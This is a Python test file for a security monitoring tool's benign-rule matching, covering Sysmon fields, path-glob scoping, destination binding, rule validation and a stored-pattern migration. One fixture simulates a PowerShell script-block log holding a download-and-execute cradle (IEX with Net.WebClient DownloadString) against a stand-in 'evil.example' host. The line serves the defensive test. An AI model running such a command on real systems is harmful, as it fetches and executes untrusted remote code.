"""Benign matching trusts structured fields, binds destinations, and keeps path globs narrow.

A PowerShell script block whose own text held "Image: ...Discord.exe" and
"Domain: cdn.discord.com" lines was tagged benign by a Discord rule, a
network event matched on any destination-like value (a URL, the reverse-DNS
host name), and "*/powershell.exe" passed the bare-filename guard because
"*" crossed path separators.  Now message lines count only for fixed
layouts and only without structured data, each event type has one
destination field, "*" stays within a path segment ("**" crosses), broad
directory patterns are refused on create and update and flagged on stored
rules, and stored patterns were rewritten once so they keep their meaning.
"""
import asyncio
import json
import re
import sqlite3
import tempfile
import unittest
from pathlib import Path

from fastapi.testclient import TestClient

from app import auth as auth_module
from app import benign, database
from app.config import settings
from app.database import init_db
from app.main import app

SYSMON = "Microsoft-Windows-Sysmon/Operational"
BS = chr(92)


def win(*parts):
    return BS.join(parts)


DISCORD = win("C:", "Users", "test", "AppData", "Local", "Discord", "app-1.0.9269", "Discord.exe")
DISCORD_RULE = win("C:", "Users", "*", "AppData", "Local", "Discord", "**", "Discord.exe")


def rule(match, rule_id=1):
    return benign.compile_rule({"id": rule_id, "scope": "all", "computer": None, "match_json": match})


def tagged(event, *rules):
    return benign.evaluate_event(event, event.get("source_computer"), list(rules))


class MatchingTest(unittest.TestCase):
    def test_script_block_lines_are_not_fields(self):
        script = {
            "source_computer": "PC1", "channel": "Microsoft-Windows-PowerShell/Operational",
            "event_id": 4104,
            "message": ("Creating Scriptblock text (1 of 1):\r\n"
                        "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/p')\r\n"
                        "Image: " + DISCORD + "\r\nDomain: cdn.discord.com"),
        }
        self.assertIsNone(tagged(script, rule({"image_path": DISCORD_RULE,
                                               "destination": "*.discord.com"})))

    def test_structured_fields_win_over_message_lines(self):
        event = {
            "source_computer": "PC1", "channel": SYSMON, "event_id": 1,
            "message": "Process Create:\r\nImage: " + DISCORD,
            "event_data": {"Image": win("C:", "Windows", "System32", "cmd.exe")},
        }
        self.assertIsNone(tagged(event, rule({"image_path": DISCORD_RULE})))

    def test_fixed_layouts_take_the_first_occurrence(self):
        event = {
            "source_computer": "PC1", "channel": SYSMON, "event_id": 1,
            "message": ("Process Create:\r\nImage: " + win("C:", "tmp", "evil.exe")
                        + "\r\nCommandLine: x\r\nImage: " + DISCORD),
        }
        self.assertIsNone(tagged(event, rule({"image_path": DISCORD_RULE})))

    def test_network_events_bind_to_the_destination_ip(self):
        connection = {
            "source_computer": "PC1", "channel": SYSMON, "event_id": 3,
            "event_data": {"Image": DISCORD, "DestinationIp": "203.0.113.66",
                           "DestinationHostname": "gateway.discord.gg",
                           "url": "https://cdn.discord.com/x"},
        }
        self.assertIsNone(tagged(connection, rule({"image_path": DISCORD_RULE,
                                                   "destination": "*.discord.gg"})))
        self.assertIsNone(tagged(connection, rule({"image_path": DISCORD_RULE,
                                                   "destination": "cdn.discord.com"})))
        self.assertEqual(tagged(connection, rule({"image_path": DISCORD_RULE,
                                                  "destination": "203.0.113.*"})), 1)

    def test_single_star_stays_within_a_segment(self):
        narrow = rule({"image_path": win("C:", "Users", "*", "tool.exe")})
        deep = rule({"image_path": win("C:", "Users", "**", "tool.exe")})
        one = {"source_computer": "PC1", "event_data": {"Image": win("C:", "Users", "a", "tool.exe")}}
        two = {"source_computer": "PC1", "event_data": {"Image": win("C:", "Users", "a", "b", "tool.exe")}}
        self.assertEqual(tagged(one, narrow), 1)
        self.assertIsNone(tagged(two, narrow))
        self.assertEqual(tagged(two, deep), 1)


class ValidationTest(unittest.TestCase):
    def test_broad_directories_are_refused_on_create(self):
        for pattern in ("*" + BS + "Discord.exe", "**" + BS + "Discord.exe",
                        win("C:", "**", "Discord.exe"), "/**/bash", "*/bash"):
            with self.subTest(pattern=pattern):
                with self.assertRaises(benign.RuleValidationError):
                    benign.validate_match({"image_path": pattern})
                # Loading stays lenient and flags the rule instead.
                self.assertEqual(benign.validate_match({"image_path": pattern}, strict=False),
                                 {"image_path": pattern})
                self.assertIn("image_path directory is only wildcards",
                              benign.review_reasons({"image_path": pattern}))
        accepted = benign.validate_match({"image_path": win("C:", "Program Files", "Vendor", "**", "app.exe")})
        self.assertIn("Vendor", accepted["image_path"])

    def test_a_question_mark_is_a_literal_character(self):
        # Matching never treated "?" as a wildcard, so validation does not
        # either: it names a file, a folder or a destination like any letter.
        for pattern in (win("C:", "Program Files", "Vendor", "?"), win("C:", "?", "app.exe"), "/opt/?/tool"):
            with self.subTest(pattern=pattern):
                self.assertEqual(benign.validate_match({"image_path": pattern}), {"image_path": pattern})
                self.assertEqual(benign.review_reasons({"image_path": pattern}), [])
        self.assertEqual(benign.validate_match({"destination": "?"}), {"destination": "?"})

        def event(**fields):
            return {"source_computer": "PC1", "event_data": fields}
        literal_destination = rule({"destination": "?"})
        self.assertIsNone(tagged(event(destination_ip="a"), literal_destination))
        self.assertEqual(tagged(event(destination_ip="?"), literal_destination), 1)
        literal_folder = rule({"image_path": "/opt/?/tool"})
        self.assertIsNone(tagged(event(Image="/opt/a/tool"), literal_folder))
        self.assertEqual(tagged(event(Image="/opt/?/tool"), literal_folder), 1)

    def test_user_writable_locations_need_review(self):
        self.assertEqual(benign.review_reasons({"image_path": DISCORD_RULE}),
                         ["image_path is in a location ordinary users can write to"])
        self.assertEqual(benign.review_reasons({"image_path": "/usr/bin/curl"}), [])


class _ApiCase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.path = str(Path(self.tmp.name) / "events.db")
        self._saved = {n: getattr(settings, n) for n in ("auth_mode", "database_url", "ingest_token")}
        self._old_db_path = database.DB_PATH
        database.DB_PATH = self.path
        settings.database_url = f"sqlite+aiosqlite:///{self.path}"
        settings.auth_mode = auth_module.settings.auth_mode = "none"
        settings.ingest_token = ""

    def tearDown(self):
        for name, value in self._saved.items():
            setattr(settings, name, value)
        auth_module.settings.auth_mode = self._saved["auth_mode"]
        database.DB_PATH = self._old_db_path
        self.tmp.cleanup()


class ApiTest(_ApiCase):
    def setUp(self):
        super().setUp()
        asyncio.run(init_db())
        self.client = TestClient(app)

    def tearDown(self):
        self.client.close()
        super().tearDown()

    def test_api_refuses_broad_patterns_and_flags_stored_ones(self):
        payload = {"name": "n", "note": "reviewed", "scope": "all", "match": {"image_path": "*/bash"}}
        self.assertEqual(self.client.post("/api/v1/benign-rules", json=payload).status_code, 400)
        preview = {"match": {"image_path": "*/bash"}, "scope": "all"}
        self.assertEqual(self.client.post("/api/v1/benign-rules/preview", json=preview).status_code, 400)
        conn = sqlite3.connect(self.path)
        conn.execute("INSERT INTO benign_rules (name, note, match_json, scope, mode) "
                     "VALUES ('old', 'n', ?, 'all', 'tag')", (json.dumps({"image_path": "**/bash"}),))
        conn.commit()
        conn.close()
        item = self.client.get("/api/v1/benign-rules").json()["items"][0]
        self.assertTrue(item["needs_review"])
        self.assertEqual(item["review_reasons"], ["image_path directory is only wildcards"])
        rule_id = item["id"]
        patch = self.client.patch(f"/api/v1/benign-rules/{rule_id}", json={"match": {"image_path": "**/bash"}})
        self.assertEqual(patch.status_code, 400)


class GlobMigrationTest(_ApiCase):
    def old_regex(self, pattern):
        # The matching of 5419a78: every "*" crosses separators.
        normalized = pattern.replace(BS, "/").lower()
        return re.compile("^" + ".*".join(re.escape(c) for c in normalized.split("*")) + "$")

    def test_stored_patterns_keep_their_meaning(self):
        conn = sqlite3.connect(self.path)
        conn.executescript(
            "CREATE TABLE benign_rules (id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL,"
            " note TEXT, match_json TEXT NOT NULL, scope TEXT NOT NULL DEFAULT 'computer',"
            " computer TEXT, mode TEXT NOT NULL DEFAULT 'shadow', shadow_until TEXT, expires_at TEXT,"
            " enabled INTEGER NOT NULL DEFAULT 1, created_at TEXT, created_by TEXT,"
            " match_count INTEGER NOT NULL DEFAULT 0, last_matched_at TEXT);"
        )
        patterns = ["*" + BS + "Discord.exe", win("C:", "Users", "*", "AppData", "**", "x.exe"),
                    "/opt/*/bin/tool", win("C:", "Program Files", "App", "app.exe")]
        for pattern in patterns:
            conn.execute("INSERT INTO benign_rules (name, match_json, scope) VALUES ('r', ?, 'all')",
                         (json.dumps({"image_path": pattern, "channel": SYSMON}),))
        conn.commit()
        conn.close()
        with self.assertLogs("app.database", level="WARNING"):
            asyncio.run(init_db())
        asyncio.run(init_db())  # the marker makes it run once
        conn = sqlite3.connect(self.path)
        stored = [json.loads(r[0])["image_path"] for r in conn.execute("SELECT match_json FROM benign_rules ORDER BY id")]
        conn.close()
        self.assertEqual(stored[0], "**" + BS + "Discord.exe")
        self.assertEqual(stored[3], patterns[3])
        paths = [DISCORD, win("C:", "Users", "a", "AppData", "b", "c", "x.exe"), "/opt/a/b/bin/tool",
                 "/opt/a/bin/tool", win("C:", "Program Files", "App", "app.exe"), win("D:", "Discord.exe")]
        for before, after in zip(patterns, stored):
            new = rule({"image_path": after})
            for path in paths:
                with self.subTest(pattern=before, path=path):
                    event = {"source_computer": "PC1", "event_data": {"Image": path}}
                    old_match = self.old_regex(before).match(path.replace(BS, "/").lower()) is not None
                    self.assertEqual(tagged(event, new) == 1, old_match)


if __name__ == "__main__":
    unittest.main()
